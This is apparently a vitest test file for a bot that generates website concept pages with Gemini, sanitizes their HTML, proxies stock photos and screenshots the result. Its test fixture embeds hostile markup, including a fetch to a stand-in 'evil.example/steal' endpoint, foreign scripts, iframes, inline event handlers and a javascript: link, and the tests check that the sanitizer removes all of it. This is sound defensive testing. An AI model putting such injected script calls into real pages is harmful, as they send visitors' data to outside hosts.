import { describe, expect, it } from 'vitest';
import { fakeFetch, jsonResponse } from './helpers.js';
import { findPhotos } from '../src/stockphotos.js';
import { handlePhotoRequest, photoUrl, clearPhotoCache } from '../src/photoproxy.js';
import { setupBot, paired, screen, GEM } from './botharness.js';
import { ingest } from '../src/leads.js';
import { conceptUrl, getConcept, handleConceptRequest, sanitizeConcept, screenshotApiUrl, CONCEPT_CSP } from '../src/concept.js';
import { buildConceptPrompt, stripGradients, DIRECTIONS, PALETTES, FONT_PAIRS } from '../src/concept.js';
import type { Candidate } from '../src/sources/types.js';

const NOW = new Date('2026-12-13T10:00:00Z');
const cand = (o: Partial<Candidate> & { ref: string; name: string }): Candidate => ({ source: 'osm', city: 'Rīga', category: 'cafe', ...o });
const GSAP = 'https://cdn.jsdelivr.net/npm/gsap@3.12.5/dist/gsap.min.js';
const PAGE = `<!doctype html><html><head><title>x</title><link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Syne"><link rel="stylesheet" href="https://evil.example/x.css"><style>@import url("https://evil.example/a.css");body{background:url(https://evil.example/p.png)}h1{font-size:12vw}</style></head><body onload="x()"><script>fetch('https://evil.example/steal')</script><script src="https://evil.example/x.js"></script><script src="${GSAP}"></script><script>if (window.gsap) { gsap.from('h1', { y: 40 }); const one = 1; }</script><h1 onclick="y()">Kafe — rīts</h1><a href="https://evil.example">x</a><a href="javascript:alert(1)">y</a><iframe src="https://evil.example"></iframe><p>${'Teksts '.repeat(300)}</p></body></html>`;
const ok = (html: string) => ({ candidates: [{ content: { parts: [{ text: '```html\n' + html + '\n```' }] }, finishReason: 'STOP' }] });
const COMMONS3 = { query: { pages: ['A', 'B', 'C'].map((n) => ({ title: `File:Room ${n}.jpg`, imageinfo: [{ thumburl: `https://upload.wikimedia.org/wikipedia/commons/thumb/${n}/${n}${n}/Room_${n}.jpg/1600px-Room_${n}.jpg`, width: 4000, height: 2600, mime: 'image/jpeg' }] })) } };
const image = () => ({ ok: true, status: 200, text: async () => '', json: async () => ({}), arrayBuffer: async () => new Uint8Array(5000).buffer, headers: { get: () => 'image/jpeg' } });

function setup(handler?: (url: string) => ReturnType<typeof jsonResponse> | ReturnType<typeof image>) {
  const t = setupBot((url) => {
    if (/^https:\/\/(?:upload\.wikimedia\.org|images\.pexels\.com|images\.unsplash\.com|pixabay\.com(?=\/(?!api))|cdn\.pixabay\.com)\//.test(url)) return image() as unknown as ReturnType<typeof jsonResponse>;
    if (handler) { const r = handler(url); if (r) return r as ReturnType<typeof jsonResponse>; }
    if (url.includes('commons.wikimedia.org')) return jsonResponse(COMMONS3);
    if (url.includes('generativelanguage')) return jsonResponse(ok(PAGE));
    if (url.includes('api.microlink.io')) return image() as unknown as ReturnType<typeof jsonResponse>;
    return jsonResponse({}, 404);
  });
  t.ctx.conceptUrl = (c) => conceptUrl('https://bot.onrender.com', t.secrets, c);
  t.ctx.photoUrl = (l, i) => photoUrl('https://bot.onrender.com', t.secrets, l, i);
  const r = ingest(t.db, cand({ ref: 'node/1', name: 'Kafe', phone: '+371 26123456' }), NOW);
  return { ...t, id: (r as { id: number }).id };
}

describe('концепт сайта', () => {
  it('очистка убирает скрипты, чужие ресурсы и обработчики, оставляя шрифты', () => {
    const h = sanitizeConcept(PAGE, 'lv');
    expect(h).not.toMatch(/<iframe|onload|onclick|evil\.example|javascript:|fetch\(/i);
    expect(h.match(/<script/g)).toHaveLength(2);
    expect(h).toContain(`<script src="${GSAP}"></script>`);
    expect(h).toContain("const one = 1;");
    expect(h).toContain('fonts.googleapis.com');
    expect(h).toContain('lang="lv"');
    expect(h).toContain('viewport');
    expect(/[—–]/.test(h)).toBe(false);
    expect(() => sanitizeConcept('просто текст', 'lv')).toThrow(/неполную/);
  });
  it('промпт: без Google-данных, с типом бизнеса и запретом выдумок', () => {
    const t = setup();
    const lead = t.db.prepare('SELECT * FROM leads WHERE id = ?').get(t.id) as never;
    const photo = { url: 'https://images.pexels.com/photos/1/x.jpeg', width: 1880, height: 1250, desc: 'cafe interior', source: 'pexels' as const, credit: 'A' };
    const p = buildConceptPrompt(lead, undefined, 'lv', { direction: DIRECTIONS[0], palette: PALETTES[0], fonts: FONT_PAIRS[0]!, queries: [] }, [photo]);
    expect(p).toContain('Latvian');
    expect(p).toContain('Kafe');
    expect(p).toMatch(/NEVER invent/);
    expect(p).toContain('swiper@11.1.14');
    expect(p).toContain('gsap@3.12.5');
    expect(p).toContain(FONT_PAIRS[0]!.link);
    expect(p).toMatch(/NO gradients of any kind/);
    expect(p).toContain(photo.url);
    expect(p).toContain('SLIDESHOW');
  });
  it('градиенты вырезаются целиком, в том числе вложенные скобки', () => {
    expect(stripGradients('a{background:linear-gradient(90deg, rgba(0,0,0,.5) 0%, #fff 100%);color:red}')).toBe('a{background:none;color:red}');
    expect(stripGradients('b{background:url(x), repeating-radial-gradient(circle at 10% 10%, red, blue 3px)}')).toBe('b{background:url(x), none}');
    const h = sanitizeConcept(PAGE.replace('h1{', 'h1{background:linear-gradient(red,blue);backdrop-filter:blur(8px);'), 'lv');
    expect(h).not.toMatch(/gradient|backdrop/i);
  });
  it('выдуманный адрес фото заменяется настоящим, битых картинок не остаётся', () => {
    const ok1 = 'https://images.pexels.com/photos/1/a.jpeg', ok2 = 'https://images.pexels.com/photos/2/b.jpeg';
    const h = sanitizeConcept(PAGE.replace('<h1', '<img src="https://images.pexels.com/photos/999/made-up.jpeg"><img src="https://upload.wikimedia.org/x/fake.jpg"><h1'), 'lv', [ok1, ok2]);
    expect(h).not.toMatch(/made-up|fake\.jpg/);
    expect(h).toContain(`src="${ok1}"`);
    expect(h).toContain(`src="${ok2}"`);
  });
  it('картинка, которая не открывается, в подборку не попадает', async () => {
    const good = 'https://images.pexels.com/photos/10/ok.jpeg', bad = 'https://images.pexels.com/photos/11/bad.jpeg';
    const f = fakeFetch((url) => (url.includes('api.pexels.com') ? jsonResponse({ photos: [bad, good, good.replace('/10/', '/12/'), good.replace('/10/', '/13/')].map((u) => ({ width: 1880, height: 1250, alt: 'x', photographer: 'P', src: { large2x: u } })) }) : url === bad ? jsonResponse({}, 404) : (image() as never)));
    const photos = await findPhotos(f, ['a'], { pexels: 'k'.repeat(30) }, 6);
    expect(photos.map((p) => p.url)).not.toContain(bad);
    expect(photos.length).toBeGreaterThanOrEqual(2);
  });
  it('разрешённые фото остаются, чужие картинки убираются', () => {
    const ok = 'https://images.pexels.com/photos/9/ok.jpeg?w=1600';
    const raw = PAGE.replace('<h1', `<img src="${ok}" alt="x"><img src="https://evil.example/t.png"><div style="background-image:url(${ok})"></div><h1`);
    const h = sanitizeConcept(raw, 'lv', [ok]);
    expect(h.split(ok).length - 1).toBe(2);
    expect(h).not.toContain('evil.example');
  });
  it('кнопка «Концепт» на карточке лида', async () => {
    const t = setup(); await paired(t);
    const card = screen(await t.cb(`ld:${t.id}:n`));
    expect((card.buttons ?? []).flat().some((b) => b.data === `cc:${t.id}`)).toBe(true);
  });
  it('создаёт концепт, снимает два скриншота и присылает их в чат', async () => {
    const t = setup(); await paired(t); t.secrets.set('gemini_api_key', GEM);
    const r = screen(await t.cb(`cc:${t.id}`));
    expect(r.text).toContain('Скриншоты (2)');
    const c = getConcept(t.db, t.id)!;
    expect(c.html).not.toContain('evil.example');
    const photos = t.sent.flatMap((s) => s.r.photos ?? []);
    expect(photos.map((p) => p.caption)).toEqual(['Десктоп: Kafe', 'Телефон: Kafe']);
    const shots = t.fetch.calls.filter((x) => x.url.includes('api.microlink.io')).map((x) => decodeURIComponent(x.url));
    expect(shots).toHaveLength(2);
    expect(shots.some((u) => u.includes('viewport.width=1440'))).toBe(true);
    expect(shots.some((u) => u.includes('viewport.width=390') && u.includes('viewport.isMobile=true'))).toBe(true);
    expect(shots[0]).toContain('https://bot.onrender.com/c/' + t.id + '?t=');
    expect((r.buttons ?? []).flat().some((b) => b.url?.startsWith('https://bot.onrender.com/c/'))).toBe(true);
  });
  it('повторное нажатие не вызывает Gemini, «Новый вариант» вызывает', async () => {
    const t = setup(); await paired(t); t.secrets.set('gemini_api_key', GEM);
    const gem = () => t.fetch.calls.filter((c) => c.url.includes('generativelanguage')).length;
    await t.cb(`cc:${t.id}`);
    const n = gem();
    await t.cb(`cc:${t.id}`);
    expect(gem()).toBe(n);
    await t.cb(`ccn:${t.id}`);
    expect(gem()).toBeGreaterThan(n);
  });
  it('страница отдаётся только с правильной подписью и без концепта даёт 404', async () => {
    const t = setup(); await paired(t); t.secrets.set('gemini_api_key', GEM);
    expect(handleConceptRequest(t.db, t.secrets, `/c/${t.id}?t=${'0'.repeat(24)}`)!.status).toBe(404);
    await t.cb(`cc:${t.id}`);
    const url = new URL(t.ctx.conceptUrl!({ lead_id: t.id, created_at: getConcept(t.db, t.id)!.created_at })!);
    const ok1 = handleConceptRequest(t.db, t.secrets, url.pathname + url.search)!;
    expect(ok1.status).toBe(200);
    expect(ok1.html).toContain('<h1');
    expect(handleConceptRequest(t.db, t.secrets, `/c/${t.id + 1}?t=${url.searchParams.get('t')}`)!.status).toBe(404);
    expect(handleConceptRequest(t.db, t.secrets, '/x')).toBeNull();
    expect(CONCEPT_CSP).toContain("default-src 'none'");
  });
  it('фото: Pexels при наличии ключа, иначе Wikimedia Commons; в страницу попадают только найденные адреса', async () => {
    const px = 'https://images.pexels.com/photos/77/room.jpeg?auto=compress&w=940';
    const cm = 'https://upload.wikimedia.org/wikipedia/commons/thumb/a/ab/Room.jpg/1600px-Room.jpg';
    const page = (u: string) => PAGE.replace('<h1', `<img src="${u}" alt="x"><img src="https://upload.wikimedia.org/hallucinated.jpg"><h1`);
    // с ключом Pexels
    let t = setup((url) => {
      if (url.includes('api.pexels.com')) return jsonResponse({ photos: [px, px.replace('/77/', '/78/'), px.replace('/77/', '/79/')].map((u) => ({ width: 1880, height: 1250, alt: 'room', photographer: 'P', src: { large2x: u } })) });
      if (url.includes('generativelanguage')) return jsonResponse(ok(page(px)));
      return undefined as never;
    });
    await paired(t); t.secrets.set('gemini_api_key', GEM); t.secrets.set('pexels_api_key', 'x'.repeat(40));
    let r = screen(await t.cb(`cc:${t.id}`));
    expect(r.text).toMatch(/Pexels/);
    expect(t.fetch.calls.some((c) => c.url.includes('api.pexels.com') && c.headers?.authorization === 'x'.repeat(40))).toBe(true);
    expect(getConcept(t.db, t.id)!.html).toMatch(new RegExp(`https://bot\\.onrender\\.com/p/${t.id}/1\\?t=[0-9a-f]{24}`));
    expect(getConcept(t.db, t.id)!.html).not.toContain('pexels.com');
    expect(getConcept(t.db, t.id)!.html).not.toContain('hallucinated');
    expect((t.db.prepare('SELECT url FROM concept_photos WHERE lead_id = ? ORDER BY idx').all(t.id) as { url: string }[])[0]!.url).toBe(px);
    // без ключа: Commons
    t = setup((url) => {
      if (url.includes('commons.wikimedia.org')) return jsonResponse({ query: { pages: [{ title: 'File:Room.jpg', imageinfo: [{ thumburl: cm, width: 4000, height: 2600, mime: 'image/jpeg', extmetadata: { Artist: { value: '<a>Ann</a>' } } }, { thumburl: 'https://upload.wikimedia.org/x/Map.jpg', width: 4000, height: 2600, mime: 'image/jpeg' }] }, { title: 'File:City map.jpg', imageinfo: [{ thumburl: 'https://upload.wikimedia.org/x/map.jpg', width: 4000, height: 2600, mime: 'image/jpeg' }] }, ...COMMONS3.query.pages] } });
      if (url.includes('generativelanguage')) return jsonResponse(ok(page(cm)));
      return undefined as never;
    });
    await paired(t); t.secrets.set('gemini_api_key', GEM);
    r = screen(await t.cb(`cc:${t.id}`));
    expect(r.text).toMatch(/Wikimedia Commons/);
    expect(r.text).toMatch(/ключом Unsplash, Pexels или Pixabay/);
    expect(getConcept(t.db, t.id)!.html).toContain(`/p/${t.id}/1?t=`);
    expect((t.db.prepare('SELECT url FROM concept_photos WHERE lead_id = ? AND idx = 1').get(t.id) as { url: string }).url).toBe(cm);
    expect(t.fetch.calls.filter((c) => c.url.includes('commons.wikimedia.org')).every((c) => !!c.headers?.['user-agent'])).toBe(true);
  });
  it('Unsplash и Pixabay: ключи используются, адреса попадают на страницу', async () => {
    const un = (n: number) => `https://images.unsplash.com/photo-${n}?ixid=abc`;
    const pb = (n: number) => `https://pixabay.com/get/g${n}_1280.jpg`;
    let t = setup((url) => {
      if (url.includes('api.unsplash.com')) return jsonResponse({ results: [1, 2, 3].map((n) => ({ width: 6000, height: 4000, alt_description: 'cafe', user: { name: 'U' }, urls: { raw: un(n) } })) });
      if (url.includes('generativelanguage')) return jsonResponse(ok(PAGE.replace('<h1', `<img src="${un(1)}&w=1600&q=80&fm=jpg&fit=max"><h1`)));
      return undefined as never;
    });
    await paired(t); t.secrets.set('gemini_api_key', GEM); t.secrets.set('unsplash_access_key', 'k'.repeat(30));
    let r = screen(await t.cb(`cc:${t.id}`));
    expect(r.text).toMatch(/Unsplash/);
    expect(t.fetch.calls.find((c) => c.url.includes('api.unsplash.com'))!.headers?.authorization).toBe(`Client-ID ${'k'.repeat(30)}`);
    expect(getConcept(t.db, t.id)!.html).toContain(`/p/${t.id}/1?t=`);
    expect((t.db.prepare('SELECT url FROM concept_photos WHERE lead_id = ? AND idx = 1').get(t.id) as { url: string }).url).toContain('images.unsplash.com/photo-1');
    t = setup((url) => {
      if (url.includes('pixabay.com/api')) return jsonResponse({ hits: [1, 2, 3].map((n) => ({ largeImageURL: pb(n), imageWidth: 5000, imageHeight: 3000, tags: 'cafe, coffee', user: 'P' })) });
      if (url.includes('generativelanguage')) return jsonResponse(ok(PAGE.replace('<h1', `<img src="${pb(2)}"><h1`)));
      return undefined as never;
    });
    await paired(t); t.secrets.set('gemini_api_key', GEM); t.secrets.set('pixabay_api_key', '12345678-' + 'a'.repeat(25));
    r = screen(await t.cb(`cc:${t.id}`));
    expect(r.text).toMatch(/Pixabay/);
    expect(getConcept(t.db, t.id)!.html).toContain(`/p/${t.id}/`);
    expect((t.db.prepare('SELECT url FROM concept_photos WHERE lead_id = ?').all(t.id) as { url: string }[]).map((x) => x.url)).toContain(pb(2));
  });
  it('фото отдаёт сам бот: подпись, кэш, чужие адреса не скачиваются', async () => {
    const t = setup(); await paired(t); t.secrets.set('gemini_api_key', GEM);
    await t.cb(`cc:${t.id}`);
    clearPhotoCache();
    const u = new URL(photoUrl('https://bot.onrender.com', t.secrets, t.id, 1));
    const before = t.fetch.calls.length;
    const r1 = (await handlePhotoRequest(t.db, t.secrets, t.fetch, u.pathname + u.search))!;
    expect(r1.status).toBe(200);
    expect(r1.type).toBe('image/jpeg');
    expect(r1.body.length).toBe(5000);
    const r2 = (await handlePhotoRequest(t.db, t.secrets, t.fetch, u.pathname + u.search))!;
    expect(r2.status).toBe(200);
    expect(t.fetch.calls.length).toBe(before + 1); // второй раз из кэша
    expect((await handlePhotoRequest(t.db, t.secrets, t.fetch, `/p/${t.id}/1?t=${'0'.repeat(24)}`))!.status).toBe(404);
    expect((await handlePhotoRequest(t.db, t.secrets, t.fetch, `/p/${t.id}/9?t=${u.searchParams.get('t')}`))!.status).toBe(404);
    expect(await handlePhotoRequest(t.db, t.secrets, t.fetch, '/x')).toBeNull();
    // в таблицу не попадает адрес с чужого сайта
    t.db.prepare("INSERT OR REPLACE INTO concept_photos (lead_id, idx, url) VALUES (?, 5, 'https://evil.example/a.jpg')").run(t.id);
    expect((await handlePhotoRequest(t.db, t.secrets, t.fetch, `/p/${t.id}/5?t=${u.searchParams.get('t')}`))!.status).toBe(404);
  });
  it('мало фото: Gemini не вызывается, предлагается ключ Pexels', async () => {
    const t = setup((url) => (url.includes('commons.wikimedia.org') ? jsonResponse({ query: { pages: [] } }) : (undefined as never)));
    await paired(t); t.secrets.set('gemini_api_key', GEM);
    const r = screen(await t.cb(`cc:${t.id}`));
    expect(r.text).toMatch(/Pexels/);
    expect((r.buttons ?? []).flat().map((b) => b.data)).toEqual(expect.arrayContaining(['k:pixabay', 'k:unsplash', 'k:pexels']));
    expect(getConcept(t.db, t.id)).toBeUndefined();
    // запрос на план фото (короткий) возможен, а запроса страницы быть не должно
    expect(t.fetch.calls.filter((c) => c.url.includes('generativelanguage') && (c.body ?? '').includes('Awwwards'))).toHaveLength(0);
  });
  it('сервис скриншотов отказал: концепт остаётся, ошибка объяснена', async () => {
    const t = setup((url) => (url.includes('api.microlink.io') ? ({ ok: false, status: 429, text: async () => '{}', json: async () => ({}), headers: { get: () => 'application/json' } } as never) : (undefined as never)));
    await paired(t); t.secrets.set('gemini_api_key', GEM);
    const r = screen(await t.cb(`cc:${t.id}`));
    expect(r.text).toMatch(/лимит/);
    expect(getConcept(t.db, t.id)).toBeDefined();
    expect(t.sent.flatMap((s) => s.r.photos ?? [])).toHaveLength(0);
  });
  it('без ключа Gemini и без публичного адреса понятные ответы', async () => {
    const t = setup(); await paired(t);
    expect(screen(await t.cb(`cc:${t.id}`)).text).toMatch(/ключ Gemini/);
    t.secrets.set('gemini_api_key', GEM);
    t.ctx.conceptUrl = undefined; t.ctx.photoUrl = undefined;
    expect(screen(await t.cb(`cc:${t.id}`)).text).toMatch(/публичный адрес/);
  });
  it('«Ответа нет» стирает и концепт', async () => {
    const t = setup(); await paired(t); t.secrets.set('gemini_api_key', GEM);
    await t.cb(`cc:${t.id}`);
    await t.cb(`st:${t.id}:sent:n`); await t.cb(`st:${t.id}:reminded:s`);
    await t.cb(`nr:${t.id}`); await t.cb(`nry:${t.id}`);
    expect(getConcept(t.db, t.id)).toBeUndefined();
  });
  it('адрес скриншота кодирует страницу', () => {
    const u = screenshotApiUrl('https://a.onrender.com/c/1?t=abc&r=5', 'desktop');
    expect(u.startsWith('https://api.microlink.io/?')).toBe(true);
    expect(new URL(u).searchParams.get('url')).toBe('https://a.onrender.com/c/1?t=abc&r=5');
    expect(new URL(u).searchParams.get('embed')).toBe('screenshot.url');
  });
});
